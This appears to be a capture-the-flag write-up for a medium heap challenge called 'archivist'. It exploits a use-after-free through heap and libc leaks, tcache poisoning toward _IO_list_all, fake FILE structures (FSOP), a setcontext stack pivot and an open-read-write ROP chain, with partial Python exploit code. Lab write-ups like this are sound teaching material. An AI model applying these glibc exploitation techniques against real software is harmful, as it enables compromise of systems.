# archivist — ByteShyft PWN Challenge

**Difficulty:** Medium  
**Category:** Heap / Pwn  
**Author:** ByteShyft Studios

## Connection
```
nc byteshyftstudios.com 1337
```

## Files

| File | Description |
|------|-------------|
| `chal` | Challenge binary (x86_64 ELF, PIE, Full RELRO, NX, Canary) |
| `libc.so.6` | Target libc (glibc 2.41) |
| `ld-linux-x86-64.so.2` | Target dynamic linker |

## Notes

- seccomp enforced: no `execve`, no sockets — you need an ORW solve path.  
- 60-second alarm per session.  
- Flag format: `bsg{...}`  
- Submit your flag at byteshyftstudios.com → console → `redeem bsg{...}`

## General
The challenge allows us to allocate arbitrary size chunk which musn't be longer than `(span - 0x18) > 0x4E8`. The whole bug is a `Use After Free` bug inside option `4`, it doesn't empty the freed chunk pointer.

## Exploitation
It also allows me to read / write after that so `Memory leaking` and set up `tcache poison`:
```py

add(0, 0x100, b'a'*0x100)
add(2, 0x450, b'c'*0x450)

add(1, 0x100, b'b'*0x100)

add(5, 0x400, b'5'*0x400)

retire(0)
recall(0)

heap_base = u64(r(8)) << 12
info(f'heap base: {hex(heap_base)}')

retire(1)


retire(2)
recall(2)

libc_leak = u64(r(8))
libc.address = libc_leak - 0x210b20
info(f'libc leak: {hex(libc_leak)}')
info(f'libc base: {hex(libc.address)}')

target = libc.sym.__GI__IO_list_all
victim = heap_base +0x910
res  = fake_sl(victim, target)

edit(1, p64(res).ljust(0x100, b'\0'))


add(3, 0x100, b'pad'.ljust(0x100, b'\0'))
```
> My desired chunk is `__GI__IO_list_all` in a libc section

### Fmt string with FSOP (Skippable part)
**Did you know that you can trigger `fmt str` by using fsop?**

In this step, I was trying to do some techinques such as ROP chain by fsop. Just a bonus techinque that don't affect the exploit much, you can script this if you want


```py
io = FileStructure()
io.flags = 0x3b01010101010101
io._IO_read_ptr = b'%10$p'
io._IO_write_ptr = heap_base+0x5000
io._IO_write_base = 0
io.chain = libc.sym._IO_2_1_stderr_
io.vtable = libc.sym._IO_wfile_jumps
io._lock = heap_base+0xb20
io._wide_data = heap_base +0xa00 -0xe0# check later
```
This is the layout of my fake `file_struct`:
![alt text](./assets/image.png)

If you debug at right before the program call, you can see that `rdi` is storing my `fake struct pointer`. This satisfy the conditional of `format string`, I can control that string from rdi pointer to `%10$p` to successfully leak anything I want at that time. 

![alt text](./assets/image-1.png)
> Reminder: this is just a test chain and it doesn't affect my whol solve if it is missed

### Back to main path

**Fsop conditions**

- flags = 0x3b01010101010101
- _IO_read_ptr = b'sh'
- fp->mode <= 0
- fd->write_ptr > fp_write_base
- wide_data->read_base (_IO_wfile_overflow) = wide_data->write_end (_IO_wdoallocbuf) = 0

**Example**

```py
io = FileStructure()
io.flags = 0x3b01010101010101
io._IO_read_ptr = b'sh'
io._IO_write_ptr = exe.address+0x5000
io._IO_write_base = 0
io.chain = libc.sym._IO_2_1_stdout_
io.vtable = libc.sym._IO_wfile_jumps+8
io._lock = libc.sym._IO_stdfile_2_lock
io._wide_data = exe.address +0x4490 # check later
```

If you continue from my `fmt string path`, you can chain with this second FSOP by control `io.chain` to the second fake file struct `(stderr FILE struct in this case)`. 

The only blocker is its seccomp, we cannot run `execve('/bin/sh)` method to simply get shell: 
![alt text](./assets/image-2.png)

So the last method is `open read write` strategy. This require a complete ROP chain, which requires us to stack pivot. With the existence of `setcontext`, this is possible to stack pivot by FSOP. 

Where in setcontext should we call to control the flow? 
![alt text](./assets/image-3.png)
> I call `setcontext+61` because it control `rsp` at this exact moment. 

`RDX` is `file->lock` field at the exact call moment so I can manipulate it easily

![alt text](./assets/image-4.png)

When debug, you should see that `setcontext` then run `push rcx`, which can be controlled right before that instruction. It is the `saved rip` in this time when `setcontext` execute `ret`
![alt text](./assets/image-5.png)

- When `ret`:

![alt text](./assets/image-6.png)

With controlled rsp and gadgets, we can finally rop chain to run `open read write` step and successfully get flag!!

![alt text](./assets/image-7.png)